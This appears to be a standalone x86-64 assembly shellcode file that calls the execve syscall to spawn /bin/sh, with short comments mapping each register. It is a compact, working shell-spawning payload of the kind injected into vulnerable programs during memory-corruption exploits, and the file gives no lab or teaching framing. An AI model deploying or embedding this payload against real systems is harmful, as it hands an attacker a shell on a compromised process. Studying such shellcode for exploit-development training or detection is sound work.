bits 64

; execve(path, argv, envp)
; execve    rax     0x3b
; path      rdi     0x68732f6e69622f
; argv      rsi     0
; envp      rdx     0

xor rdx, rdx
push rdx

mov rsi, rdx

mov rax, 0x68732f6e69622f
push rax
mov rdi, rsp

push 0x3b
pop rax

syscall
